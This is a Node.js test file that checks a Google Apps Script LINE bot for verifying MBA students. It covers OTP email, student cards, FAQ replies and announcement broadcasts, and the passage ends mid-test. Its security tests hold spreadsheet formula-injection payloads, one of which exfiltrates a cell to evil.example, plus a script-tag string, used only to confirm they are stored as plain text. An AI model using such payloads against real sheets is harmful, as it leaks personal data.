// Runs gas/Code.gs in Node with in-memory mocks of the Apps Script services and
// walks the main flows: setup → status → OTP → verify → conflicts → webhook replies.
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const crypto = require('crypto');
const assert = require('assert');

const props = {};
const cache = {};
const sent = { mails: [], line: [] };
const files = {};
const reads = { n: 0, verify: 0 };
const quoted = []; // values written with a leading ' (stored as plain text, like Google Sheets)
const cell = c => (typeof c === 'string' && c[0] === "'") ? (quoted.push(c), c.slice(1)) : c;
let fileSeq = 0;

function makeSheet(name, book) {
  const data = [];
  const width = () => Math.max(0, ...data.map(r => r.length));
  const pad = () => data.map(r => { const o = r.slice(); while (o.length < width()) o.push(''); return o; });
  const range = (row, col, nr, nc) => ({
    setValues(v) { v.forEach((r, i) => r.forEach((c, j) => { while (data.length < row + i) data.push([]); data[row - 1 + i][col - 1 + j] = cell(c); })); return this; },
    getValues() { const p = pad(); return Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => ((p[row - 1 + i] || [])[col - 1 + j] ?? ''))); },
    setFontWeight() { return this; }, setBackground() { return this; }, setFontColor() { return this; },
    setNumberFormat() { return this; }, setDataValidation() { return this; }, insertCheckboxes() { return this; }, getRow() { return row; },
    setValue(v) { return this.setValues([[v]]); }, getDisplayValue() { return String(this.getValues()[0][0] ?? ''); },
  });
  return {
    _data: data, getName: () => name, getParent: () => book,
    setName(n) { if (book) { delete book._sheets[name]; book._sheets[n] = this; } name = n; return this; },
    copyTo(target) { const c = target.insertSheet('Copy of ' + name); data.forEach(r => c._data.push(r.slice())); return c; },
    deleteRow(i) { data.splice(i - 1, 1); },
    getDataRange: () => { reads.n++; return { getValues: () => pad().map(r => r.slice()) }; },
    getRange: (a, b, c, d) => typeof a === 'string' ? range(1, 1, 1, 1) : range(a, b, c || 1, d || 1),
    appendRow(r) { data.push(r.map(cell)); },
    getLastRow: () => data.length, getLastColumn: () => width(),
    setFrozenRows() {}, setColumnWidth() {}, deleteRows(s, n) { data.splice(s - 1, n); },
  };
}
function makeBook(id, map) {
  const book = {
    _sheets: map, _name: '', getId: () => id, rename(n) { book._name = n; }, getUrl: () => 'https://docs.google.com/spreadsheets/d/' + id + '/edit',
    getSheetByName: n => map[n] || null,
    insertSheet: n => (map[n] = makeSheet(n, book)),
    getSheets: () => Object.values(map),
    deleteSheet(sh) { delete map[sh.getName()]; },
  };
  return book;
}
const sheets = {};
const spreadsheet = makeBook('SHEET1', sheets);
const books = { SHEET1: spreadsheet };

let verifyAs = { sub: 'U_alice', name: 'Alice' };
const ctx = {
  console, Date, Math, JSON, RegExp, String, Number, Object, Array, Error, isNaN, parseInt, encodeURIComponent,
  PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] ?? null, setProperty: (k, v) => { props[k] = String(v); } }) },
  CacheService: { getScriptCache: () => ({ get: k => cache[k] ?? null, put: (k, v) => { cache[k] = v; }, remove: k => { delete cache[k]; } }) },
  LockService: { getScriptLock: () => ({ waitLock() {}, tryLock: () => true, releaseLock() {} }) },
  SpreadsheetApp: {
    openById: id => { if (!books[id]) throw new Error('no spreadsheet ' + id); return books[id]; }, getActiveSpreadsheet: () => spreadsheet,
    create: name => { const id = 'SHEET' + (Object.keys(books).length + 1); const b = makeBook(id, {}); b._name = name; b.insertSheet('Sheet1'); return (books[id] = b); },
    newDataValidation: () => ({ requireValueInList() { return this; }, build() { return {}; } }),
    getUi: () => { throw new Error('no ui'); },
  },
  DriveApp: {
    createFolder: () => ({ getId: () => 'FOLDER1' }),
    getFolderById: () => ({ createFile: blob => { const id = 'F' + (++fileSeq); files[id] = blob; return { getId: () => id }; } }),
    getFileById: id => { if (!files[id]) throw new Error('nofile'); return { setTrashed() { delete files[id]; }, getBlob: () => files[id] }; },
  },
  MailApp: { sendEmail: o => sent.mails.push(o), getRemainingDailyQuota: () => 100 },
  UrlFetchApp: {
    fetch(url, opts) {
      if (url.includes('oauth2/v2.1/verify')) {
        reads.verify++;
        if (opts.payload.id_token === 'jwt-exp') return { getResponseCode: () => 200, getContentText: () => JSON.stringify({ ...verifyAs, exp: Math.floor(Date.now() / 1000) + 3600 }) };
        const ok = opts.payload.id_token === 'good';
        return { getResponseCode: () => ok ? 200 : 400, getContentText: () => JSON.stringify(ok ? verifyAs : { error: 'invalid' }) };
      }
      if (url.includes('oauth2/v3/token')) {
        sent.tokenReqs = (sent.tokenReqs || 0) + 1;
        const good = opts.payload.client_secret === '0123456789abcdef0123456789abcdef' && opts.payload.client_id === '2012960292';
        return { getResponseCode: () => good ? 200 : 400, getContentText: () => good ? '{"access_token":"STATELESS","expires_in":900}' : '{"error":"invalid_client"}' };
      }
      if (url.includes('/bot/info')) return { getResponseCode: () => opts.headers.Authorization === 'Bearer tok' || opts.headers.Authorization === 'Bearer STATELESS' ? 200 : 401, getContentText: () => '{"displayName":"UBS MBA"}' };
      if (url.includes('/bot/info')) return { getResponseCode: () => 200, getContentText: () => '{"displayName":"UBS MBA"}' };
      if (url.endsWith('/quota')) return { getResponseCode: () => 200, getContentText: () => '{"type":"limited","value":300}' };
      if (url.endsWith('/quota/consumption')) return { getResponseCode: () => 200, getContentText: () => '{"totalUsage":12}' };
      sent.line.push({ url, body: JSON.parse(opts.payload), auth: opts.headers && opts.headers.Authorization, method: opts.method });
      return { getResponseCode: () => 200, getContentText: () => '{}' };
    },
  },
  Utilities: {
    DigestAlgorithm: { SHA_256: 'sha256' }, Charset: { UTF_8: 'utf8' },
    computeDigest: (alg, s) => Array.from(crypto.createHash('sha256').update(s, 'utf8').digest()).map(b => (b > 127 ? b - 256 : b)),
    getUuid: () => crypto.randomUUID(),
    formatDate: (d, tz, p) => {
      const t = new Date(d.getTime() + 7 * 3600e3).toISOString();
      return p.replace('yyyy', t.slice(0, 4)).replace('MM', t.slice(5, 7)).replace('dd', t.slice(8, 10)).replace('HH', t.slice(11, 13)).replace('mm', t.slice(14, 16)).replace('ss', t.slice(17, 19)).replace('d MMM', t.slice(8, 10) + ' ' + t.slice(5, 7));
    },
    base64Decode: s => Array.from(Buffer.from(s, 'base64')),
    base64Encode: b => Buffer.from(b).toString('base64'),
    newBlob: (bytes, type, name) => ({ getBytes: () => bytes, getContentType: () => type, getName: () => name }),
  },
  ContentService: { MimeType: { JSON: 'json' }, createTextOutput: s => ({ setMimeType() { return { body: JSON.parse(s) }; } }) },
  ScriptApp: { getService: () => ({ getUrl: () => 'https://script.google.com/macros/s/TEST/exec' }) },
  Logger: { log() {} },
};
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(path.join(__dirname, '../gas/Code.gs'), 'utf8') + '\n;this.__x={setup,doPost,doGet,getConfig_,readRows_};', ctx);
const G = ctx.__x;

// tests edit sheet data directly, like staff do in the UI → fire onEdit first (as Sheets would)
const api = (action, data = {}, token = 'good') => { ctx.onEdit(); return G.doPost({ postData: { contents: JSON.stringify({ action, idToken: token, ...data }) }, parameter: {} }).body; };
const hook = (events, key) => { ctx.onEdit(); return G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events }) }, parameter: { key } }).body; };
const textEv = (text, user = 'U_alice') => ({ type: 'message', replyToken: 'rt', source: { type: 'user', userId: user }, message: { type: 'text', text } });
const lastReply = () => sent.line[sent.line.length - 1].body;
const photo = 'data:image/jpeg;base64,' + Buffer.concat([Buffer.from([0xFF, 0xD8, 0xFF, 0xE0]), Buffer.from('fakejpeg')]).toString('base64');
const profile = { nameTh: 'สมหญิง ใจดี', nameEn: 'Somying Jaidee', studentId: '6612345678', program: 'MBA โลจิสติกส์', cohort: '25', phone: '081-234-5678', consent: true };
const codeFromMail = () => /: (\d{6})$/.exec(sent.mails[sent.mails.length - 1].subject)[1];
let n = 0; const ok = (c, m) => { assert.ok(c, m); n++; };

// setup + config
G.setup();
props.CHANNEL_ACCESS_TOKEN = 'tok'; props.LOGIN_CHANNEL_ID = '123';
ok(sheets.Students && sheets.FAQ && sheets.Config, 'tabs created');
ok(props.WEBHOOK_KEY && props.OTP_SALT && props.PHOTO_FOLDER_ID, 'props created');
const cfgSheet = sheets.Config;
const setCfg = (k, v) => { const r = cfgSheet._data.findIndex(x => x[0] === k); cfgSheet._data[r][1] = v; };
setCfg('LIFF_URL', 'https://liff.line.me/1-abc'); setCfg('LOGO_URL', 'https://example.github.io/assets/ubs-logo.png');
setCfg('SCHEDULE_URL', 'https://www.canva.com/design/x/view'); setCfg('DOCUMENTS_URL', 'https://drive.google.com/drive/folders/x');

// auth
ok(api('status', {}, 'bad').error === 'auth', 'bad token rejected');
let r = api('status');
ok(r.ok && r.state === 'new' && r.domains[0] === 'ubu.ac.th' && r.programs.length === 2, 'status new (2 programs)');

// email domain
ok(api('requestOtp', { email: 'a@gmail.com' }).error === 'email_domain', 'gmail rejected');
ok(api('requestOtp', { email: 'a@ubu.ac.th.evil.com' }).error === 'email_domain', 'suffix trick rejected');
ok(api('requestOtp', { email: 'a@std.ubu.ac.th' }).error === 'email_domain', 'subdomain rejected');
r = api('requestOtp', { email: ' Somying.J@UBU.ac.th ' });
ok(r.ok && r.email === 'somying.j@ubu.ac.th' && sent.mails.length === 1, 'otp sent');
ok(api('requestOtp', { email: 'somying.j@ubu.ac.th' }).error === 'cooldown', 'cooldown');
const code = codeFromMail();

// verify
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code: '000000', profile, photo }).error === 'otp_wrong', 'wrong code');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile: { ...profile, consent: false }, photo }).error === 'consent', 'consent required');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile: { ...profile, studentId: '12ab' }, photo }).error === 'student_id', 'bad sid');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile }).error === 'photo', 'photo required');
r = api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile, photo });
ok(r.ok && r.state === 'verified' && /^MBA\d\d-0001$/.test(r.card.cardNo) && r.card.photo.startsWith('data:image/jpeg'), 'verified + card');
ok(sent.line.some(x => x.url.endsWith('/push') && x.body.to === 'U_alice' && x.body.messages[0].type === 'flex'), 'card pushed');
const rows = G.readRows_('Students');
ok(rows.length === 1 && rows[0].status === 'ยืนยันแล้ว' && rows[0].student_id === '6612345678' && rows[0].phone === '0812345678', 'row saved');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile, photo }).error === 'otp_expired', 'otp single use');
r = api('status');
ok(r.state === 'verified' && r.card.nameTh === 'สมหญิง ใจดี' && r.card.programCode === 'MBA LOGISTICS', 'status verified');

// second LINE account trying same student id / email
verifyAs = { sub: 'U_bob', name: 'Bob' };
ok(api('requestOtp', { email: 'somying.j@ubu.ac.th' }).error === 'email_taken', 'email taken by other LINE');
api('requestOtp', { email: 'bob@ubu.ac.th' });
ok(api('verifyOtp', { email: 'bob@ubu.ac.th', code: codeFromMail(), profile, photo }).error === 'sid_taken', 'student id taken');

// re-verify (edit) keeps card number, replaces photo
verifyAs = { sub: 'U_alice', name: 'Alice' };
delete cache['otp:U_alice'];
api('requestOtp', { email: 'somying.j@ubu.ac.th' });
r = api('verifyOtp', { email: 'somying.j@ubu.ac.th', code: codeFromMail(), profile: { ...profile, cohort: '26' }, photo });
ok(r.ok && /-0001$/.test(r.card.cardNo) && r.card.cohort === '26' && Object.keys(files).length === 1, 'edit keeps card no, old photo trashed');
ok(G.readRows_('Students').length === 1, 'no duplicate row');

// revoke
sheets.Students._data[1][1] = 'ระงับ';
ok(api('status').state === 'revoked', 'revoked state');
sheets.Students._data[1][1] = 'ยืนยันแล้ว';

// webhook
ok(hook([textEv('คำถามที่พบบ่อย')], 'wrong').ok === false, 'webhook key enforced');
const before = sent.line.length;
hook([textEv('คำถามที่พบบ่อย')], props.WEBHOOK_KEY);
let m = lastReply().messages[0];
ok(sent.line.length === before + 1 && m.type === 'flex' && m.contents.type === 'carousel', 'faq carousel');
const firstQ = m.contents.contents[0].body.contents[0].action;
ok(firstQ.type === 'postback' && firstQ.label.length <= 20, 'faq postback label <= 20');
hook([{ type: 'postback', replyToken: 'rt', source: { type: 'user', userId: 'U_alice' }, postback: { data: firstQ.data } }], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.body.contents[0].text === 'ยืนยันตัวตนนักศึกษาทำอย่างไร', 'faq answer by postback');
hook([textEv('ไม่ได้รับรหัสเลยค่ะ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.body.contents[0].text === 'ไม่ได้รับรหัสยืนยันทางอีเมล', 'faq keyword match');
hook([textEv('ขอแผนที่มหาลัยหน่อย')], props.WEBHOOK_KEY);
{ const b = lastReply().messages[0].contents;
  ok(b.hero && b.hero.url.endsWith('ubu_map_3d.jpg') && b.hero.action.uri === b.hero.url && b.footer.contents[0].action.uri === b.hero.url, 'image link faq → hero image + full-size button'); }
hook([textEv('ใช้ gmail ได้ไหม')], props.WEBHOOK_KEY);
ok(!lastReply().messages[0].contents.hero, 'non-image faq has no hero');
hook([textEv('ค่าเทอมเท่าไหร่')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].type === 'text' && lastReply().messages[0].quickReply, 'hidden faq not answered → fallback');
const c2 = sent.line.length; hook([textEv('สวัสดีครับ')], props.WEBHOOK_KEY);
ok(sent.line.length === c2, 'fallback only once per 6h');
hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].type === 'text', 'contact placeholder when empty');
setCfg('OFFICE_PHONE', '045-353-000'); setCfg('OFFICE_PLACE', 'อาคารคณะบริหารศาสตร์');
sheets.Contacts._data[1] = ['คุณเอ', 'เจ้าหน้าที่ MBA', '0812345678', 'mba.admin', '', true];
hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.type === 'carousel' && m.contents.contents.length === 2, 'contact carousel');
ok(JSON.stringify(m).includes('tel:045353000') && JSON.stringify(m).includes('https://line.me/ti/p/~mba.admin'), 'tel + line links');
hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri.includes('canva.com/design/x'), 'schedule fallback link');
sheets.Programs._data[1][2] = 'https://www.canva.com/design/REGULAR/view';
sheets.Programs._data[2][2] = 'https://www.canva.com/design/LOGI/view';
hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.footer.contents[0].action.uri.includes('LOGI') && m.altText === 'ตารางเรียน MBA LOGISTICS', 'verified logistics student gets own schedule');
hook([textEv('ตารางเรียน', 'U_new')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.type === 'carousel' && m.contents.contents.length === 3, 'unverified gets program choices + verify bubble');
hook([textEv('เอกสาร')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri.includes('drive.google.com'), 'documents link');
hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].text === 'ยังไม่มีประกาศใหม่ในขณะนี้', 'no news');
sheets.Announcements._data.push(['2026-12-01', 'ปฐมนิเทศ MBA', 'รายละเอียด', 'https://x.y/1', '', true]);
hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.type === 'bubble', 'news bubble');
hook([textEv('บัตรนักศึกษา')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].altText.includes('สมหญิง') && JSON.stringify(lastReply()).includes('บัตรประจำตัวนักศึกษา MBA LOGISTICS'), 'card via chat shows program');
hook([textEv('บัตรนักศึกษา', 'U_new')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri === 'https://liff.line.me/1-abc', 'verify link for new user');

// Flex sanity: no empty text, labels within limits, all uris https/tel/mailto
const walk = (o, f) => { if (o && typeof o === 'object') { f(o); Object.values(o).forEach(v => walk(v, f)); } };
sent.line.forEach(x => walk(x.body, o => {
  if (o.type === 'text' && 'text' in o) ok(String(o.text).length > 0, 'non-empty text');
  if (o.type === 'uri') ok(/^(https:|tel:|mailto:)/.test(o.uri) && o.label.length <= 40, 'uri ok ' + o.uri);
}));
// --- stateless token from channel secret + auto webhook registration ---
delete props.CHANNEL_ACCESS_TOKEN;
props.CHANNEL_SECRET = '0123456789abcdef0123456789abcdef'; props.MESSAGING_CHANNEL_ID = '2012960292';
for (const k in cache) delete cache[k];
ok(ctx.accessToken_() === 'STATELESS' && ctx.accessToken_() === 'STATELESS' && sent.tokenReqs === 1, 'stateless token issued once then cached');
ok(/เชื่อม LINE Messaging API ได้/.test(ctx.checkSetup()), 'checkSetup ok with channel secret');
// secret pasted into CHANNEL_ACCESS_TOKEN by mistake still works
delete props.CHANNEL_SECRET; props.CHANNEL_ACCESS_TOKEN = '0123456789abcdef0123456789abcdef';
for (const k in cache) delete cache[k];
ok(ctx.accessToken_() === 'STATELESS', '32-hex secret in CHANNEL_ACCESS_TOKEN treated as secret');
const beforeWh = sent.line.length;
ctx.registerWebhook();
const put = sent.line.slice(beforeWh).find(x => x.url.endsWith('/webhook/endpoint'));
ok(put && put.method === 'put' && put.body.endpoint.endsWith('?key=' + props.WEBHOOK_KEY) && put.auth === 'Bearer STATELESS', 'registerWebhook PUTs endpoint with key');
// --- push announcement from sheet menu ---
{
  const alerts = []; let answer = 'YES';
  const ui = { ButtonSet: { YES_NO_CANCEL: 'ync' }, Button: { YES: 'YES', NO: 'NO', CANCEL: 'CANCEL', CLOSE: 'CLOSE' },
    alert: (...a) => { alerts.push(a.join(' | ')); return a.length > 2 ? answer : 'OK'; } };
  const ann = sheets.Announcements;
  let active = { sheet: ann, row: 2 };
  ctx.SpreadsheetApp.getUi = () => ui;
  ctx.SpreadsheetApp.getActiveSheet = () => active.sheet;
  ann.getActiveRange = () => ({ getRow: () => active.row });
  const annRow = ann._data.findIndex(r => r[1] === 'ปฐมนิเทศ MBA') + 1;
  active.row = annRow;
  let before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && call[0].body.messages[0].altText.startsWith('📢 ปฐมนิเทศ MBA'), 'broadcast announcement');
  const sentCol = ann._data[0].indexOf('ส่งเข้า LINE เมื่อ');
  ok(sentCol >= 0 && /เพื่อนทุกคน/.test(ann._data[annRow - 1][sentCol]), 'sent timestamp written');
  answer = 'NO'; before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/multicast') && call[0].body.to.length >= 1 && /เคยส่งแล้ว/.test(alerts[alerts.length - 2]), 'multicast to verified students + resend warning');
  answer = 'CANCEL'; before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.length === before, 'cancel sends nothing');
  active = { sheet: sheets.Students, row: 2 };
  before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.length === before && /Announcements/.test(alerts[alerts.length - 1]), 'wrong tab refuses');
}
// --- auto-send when "แสดง" is ticked ---
{
  const ann = sheets.Announcements;
  const toasts = [];
  const ev = (row, col) => ({ range: { getSheet: () => ann, getRow: () => row, getColumn: () => col, getNumRows: () => 1, getNumColumns: () => 1 }, source: { toast: m => toasts.push(m) } });
  ann._data.push(['2026-12-03', 'ประกาศใหม่ทดสอบ', 'รายละเอียด', '', '', false]);
  const r = ann._data.length;
  let before = sent.line.length;
  ctx.onAnnouncementEdit(ev(r, 2));
  ok(sent.line.length === before, 'title edit without tick sends nothing');
  ann._data[r - 1][5] = true;
  ctx.onAnnouncementEdit(ev(r, 6));
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && /ประกาศใหม่ทดสอบ/.test(toasts[toasts.length - 1]), 'tick แสดง → broadcast + toast');
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(r, 6));
  ok(sent.line.length === before, 'already sent → not sent twice');
  ann._data.push(['2026-12-03', '', '', '', '', true]);
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 6));
  ok(sent.line.length === before, 'tick without title sends nothing');
  ann._data[ann._data.length - 1][1] = 'หัวข้อมาทีหลัง';
  ctx.onAnnouncementEdit(ev(ann._data.length, 2));
  ok(sent.line.length === before + 1, 'title typed after tick → sent');
  sheets.Config._data.push(['AUTO_ANNOUNCE_TO', 'นักศึกษา', '']);
  ann._data.push(['2026-12-04', 'เฉพาะนักศึกษา', '', '', '', true]);
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 6));
  ok(sent.line.slice(before)[0].url.endsWith('/multicast'), 'AUTO_ANNOUNCE_TO=นักศึกษา → multicast');
  sheets.Config._data[sheets.Config._data.length - 1][1] = 'ปิด';
  ann._data.push(['2026-12-05', 'ปิดอยู่', '', '', '', true]);
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 6));
  ok(sent.line.length === before, 'AUTO_ANNOUNCE_TO=ปิด → nothing');
  ctx.onAnnouncementEdit({ range: { getSheet: () => sheets.FAQ, getRow: () => 2, getColumn: () => 6, getNumRows: () => 1, getNumColumns: () => 1 } });
  ok(sent.line.length === before, 'other tabs ignored');
}
// --- announcements synced from a Drive folder (NEWS_URL) ---
{
  const ann = sheets.Announcements;
  const mk = (id, name, created) => ({ getId: () => id, getName: () => name, getDateCreated: () => new Date(created), getDescription: () => '', getUrl: () => 'https://drive.google.com/file/d/' + id + '/view', isTrashed: () => false });
  const iter = a => { let i = 0; return { hasNext: () => i < a.length, next: () => a[i++] }; };
  let newsFiles = [mk('FILE_A', 'ประกาศ มอบ. ปฏิทินการศึกษา ปีการศึกษา 2569.pdf', '2026-12-17T04:11:08Z')];
  const subFiles = [mk('FILE_S', 'ประกาศย่อย.png', '2026-12-10T00:00:00Z')];
  const origGet = ctx.DriveApp.getFolderById;
  ctx.DriveApp.getFolderById = id => id === 'NEWSFOLDER1234'
    ? { getFiles: () => iter(newsFiles), getFolders: () => iter([{ getFiles: () => iter(subFiles), getFolders: () => iter([]) }]) }
    : origGet(id);
  const triggers = [];
  ctx.ScriptApp.getProjectTriggers = () => triggers.slice();
  ctx.ScriptApp.deleteTrigger = t => triggers.splice(triggers.indexOf(t), 1);
  ctx.ScriptApp.newTrigger = fn => ({ timeBased: () => ({ everyMinutes: m => ({ create: () => { const t = { getHandlerFunction: () => fn, m }; triggers.push(t); return t; } }) }) });
  for (const k in cache) delete cache[k];
  // no Drive folder in NEWS_URL → nothing happens
  setCfg('NEWS_URL', 'https://www.facebook.com/ubs');
  const rows0 = ann._data.length;
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  ok(ann._data.length === rows0, 'non-Drive NEWS_URL → no sync');
  // Drive folder: blank checkbox rows (FALSE) are reused, not appended after
  setCfg('NEWS_URL', 'https://drive.google.com/drive/folders/NEWSFOLDER1234?usp=drive_link');
  ann._data.push(['', '', '', '', '', false], ['', '', '', '', '', false]);
  const freeRow = ann._data.length - 1;
  for (const k in cache) delete cache[k];
  let before = sent.line.length;
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  const srcCol = ann._data[0].indexOf('ที่มา (ไฟล์ Drive)');
  const synced = ann._data.filter(r => /^Drive:/.test(r[srcCol] || ''));
  ok(srcCol > 0 && synced.length === 2, 'tap ประกาศคณะฯ syncs folder + subfolder files');
  ok(ann._data[freeRow - 1][srcCol] === 'Drive:FILE_S' && ann._data[freeRow][srcCol] === 'Drive:FILE_A', 'synced rows fill blank checkbox rows, oldest first');
  ok(ann._data[freeRow][1] === 'ประกาศ มอบ. ปฏิทินการศึกษา ปีการศึกษา 2569' && ann._data[freeRow][5] === true, 'title = file name without .pdf, ticked');
  const reply = JSON.stringify(sent.line.slice(before));
  ok(sent.line.slice(before).every(x => x.url.endsWith('/reply')) && reply.includes('ปฏิทินการศึกษา') && reply.includes('drive.google.com/file/d/FILE_A'), 'reply shows synced file with read-more link, no push');
  // throttled: second tap within 5 min doesn't re-read Drive; idempotent anyway
  newsFiles.push(mk('FILE_B', 'ประกาศใหม่.pdf', '2026-12-18T00:00:00Z'));
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  ok(!ann._data.some(r => r[srcCol] === 'Drive:FILE_B'), 'sync throttled to once per 5 min on taps');
  // staff edit title → not overwritten; menu sync adds new file, installs trigger, show mode doesn't push
  ann._data[freeRow][1] = 'ปฏิทินการศึกษา 2569 (แก้โดยเจ้าหน้าที่)';
  ctx.SpreadsheetApp.getUi = () => ({ alert: () => 'OK' });
  before = sent.line.length;
  let msg = ctx.enableNewsSync();
  ok(/เพิ่มใหม่ 1 รายการ/.test(msg) && triggers.length === 1 && triggers[0].getHandlerFunction() === 'syncNewsFolder' && triggers[0].m === 15, 'menu: sync now + 15-min trigger');
  ok(ann._data[freeRow][1] === 'ปฏิทินการศึกษา 2569 (แก้โดยเจ้าหน้าที่)', 'staff title edit kept');
  ok(sent.line.length === before, 'mode แสดง → no push');
  ok(sheets.Config._data.some(r => r[0] === 'NEWS_FOLDER_SYNC'), 'Config row NEWS_FOLDER_SYNC added');
  ctx.enableNewsSync();
  ok(triggers.length === 1, 'trigger not duplicated');
  // file removed from folder → unticked
  newsFiles = newsFiles.filter(f => f.getId() !== 'FILE_A');
  ctx.syncNewsFolder();
  ok(ann._data[freeRow][5] === false, 'removed file → แสดง unticked');
  // push mode: only files created after NEWS_SYNC_SINCE, once
  sheets.Config._data.find(r => r[0] === 'NEWS_FOLDER_SYNC')[1] = 'แสดงและส่ง';
  sheets.Config._data.filter(r => r[0] === 'AUTO_ANNOUNCE_TO').forEach(r => { r[1] = 'ทุกคน'; });
  props.NEWS_SYNC_SINCE = String(Date.parse('2026-12-18T12:00:00Z'));
  newsFiles.push(mk('FILE_C', 'ประกาศหลังเปิดส่ง.pdf', '2026-12-19T00:00:00Z'));
  before = sent.line.length;
  ctx.syncNewsFolder();
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && call[0].body.messages[0].altText.includes('ประกาศหลังเปิดส่ง'), 'push mode: new file broadcast, older file (FILE_B) not');
  before = sent.line.length;
  ctx.syncNewsFolder();
  ok(sent.line.length === before, 'push mode: not sent twice');
  sheets.Config._data.find(r => r[0] === 'NEWS_FOLDER_SYNC')[1] = 'ปิด';
  newsFiles.push(mk('FILE_D', 'ปิดอยู่.pdf', '2026-12-19T01:00:00Z'));
  ctx.syncNewsFolder();
  ok(!ann._data.some(r => r[srcCol] === 'Drive:FILE_D'), 'NEWS_FOLDER_SYNC=ปิด → no sync');
}
// --- security hardening ---
{
  // formula injection: values typed by a student (or a LINE display name) never become sheet formulas
  verifyAs = { sub: 'U_eve', name: '=HYPERLINK("https://evil.example","x")' };
  for (const k in cache) delete cache[k];
  api('requestOtp', { email: 'eve@ubu.ac.th' });
  const evil = { ...profile, studentId: '6699999999', nameTh: '=IMPORTXML("https://evil.example/?d="&C2,"//a")', cohort: '+SUM(1)', phone: '+66812345678' };
  quoted.length = 0;
  let r = api('verifyOtp', { email: 'eve@ubu.ac.th', code: codeFromMail(), profile: evil, photo });
  ok(r.ok, 'verify with odd input still works');
  ok(quoted.includes("'" + evil.nameTh) && quoted.includes("'" + evil.cohort) && quoted.includes("'" + verifyAs.name), 'formula-looking input stored as text');
  ok(!quoted.some(v => v === "'+66812345678"), 'plain +phone not quoted');
  const eve = G.readRows_('Students').find(x => x.line_user_id === 'U_eve');
  ok(eve.name_th === evil.nameTh && r.card.nameTh === evil.nameTh, 'text shows unchanged to staff/card');
  // per-email OTP limit: many LINE accounts cannot flood one inbox
  for (const k in cache) delete cache[k];
  const mails0 = sent.mails.length;
  let last;
  for (let i = 0; i < 10; i++) { verifyAs = { sub: 'U_spam' + i, name: 'S' }; last = api('requestOtp', { email: 'victim@ubu.ac.th' }); }
  ok(sent.mails.length - mails0 === 6 && last.error === 'limit', 'max 6 codes per email per day across LINE accounts');
  verifyAs = { sub: 'U_long', name: 'L' };
  ok(api('requestOtp', { email: 'a'.repeat(120) + '@ubu.ac.th' }).error === 'email_domain', 'over-long email rejected');
  // photo must really be JPEG/PNG and within size before decoding
  for (const k in cache) delete cache[k];
  api('requestOtp', { email: 'photo.t@ubu.ac.th' });
  const c = codeFromMail();
  const p2 = { ...profile, studentId: '6688888888' };
  const notJpeg = 'data:image/jpeg;base64,' + Buffer.from('<script>alert(1)</script>').toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: notJpeg }).error === 'photo', 'non-image bytes rejected');
  const pngLabelledJpeg = 'data:image/png;base64,' + Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 1, 2]).toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: pngLabelledJpeg }).error === 'photo', 'type/bytes mismatch rejected');
  const huge = 'data:image/jpeg;base64,' + '/9j/'.repeat(1100000);
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: huge }).error === 'photo', 'oversize rejected before decode');
  const png = 'data:image/png;base64,' + Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]).toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: png }).ok, 'real PNG accepted');
  // old sheet header "(Canva)" still read as schedule link after rename
  sheets.Programs._data[0][2] = 'ลิงก์ตารางเรียน (Canva)';
  ok(G.readRows_('Programs')[0].schedule_url && /REGULAR/.test(G.readRows_('Programs')[0].schedule_url), 'old Programs header still maps to schedule_url');
  // checkSetup reports public sharing of the PII sheet / photo folder
  const origFile = ctx.DriveApp.getFileById, origFolder = ctx.DriveApp.getFolderById;
